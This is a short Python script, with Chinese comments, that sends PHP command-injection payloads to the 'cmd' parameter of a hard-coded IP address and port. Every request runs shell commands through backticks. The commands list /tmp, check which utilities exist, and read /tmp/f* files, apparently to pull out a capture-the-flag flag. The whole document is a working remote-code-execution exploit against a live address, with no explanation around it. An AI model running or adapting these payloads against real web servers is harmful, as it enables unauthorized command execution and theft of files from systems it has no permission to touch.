import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(label, php):
    url=T+"?cmd="+urllib.parse.quote(php, safe="")
    b=urllib.request.urlopen(url, timeout=25).read()
    net=b[80:]
    print(f"[{label:30}] {net[:100]!r}")

print("--- /tmp 里到底有什么 ---")
run("`echo /tmp/*`0?>X",      "`echo /tmp/*`0?>X")     # 壳的 glob 展开
run("print t1-len",           "print(strlen(`echo /tmp/f*`).'|')?>X")
print("--- 各命令在不在 (which 全量) ---")
run("which tac",   "`which tac`0?>X")
run("which od",    "`which od`0?>X")
run("which sort",  "`which sort`0?>X")
run("which grep",  "`which grep`0?>X")
run("which nl",    "`which nl`0?>X")
run("which awk",   "`which awk`0?>X")
run("which sed",   "`which sed`0?>X")
print("--- 直接用能跑的命令读 ---")
run("sort",        "print(`sort /tmp/f*`)?>X")
run("od -c 长度",  "print(strlen(`od /tmp/f*`).'|')?>X")
run("awk",         "print(`awk 1 /tmp/f*`)?>X")
run("for 循环",    "print(`for x in /tmp/f*;do echo $x;done`)?>X")
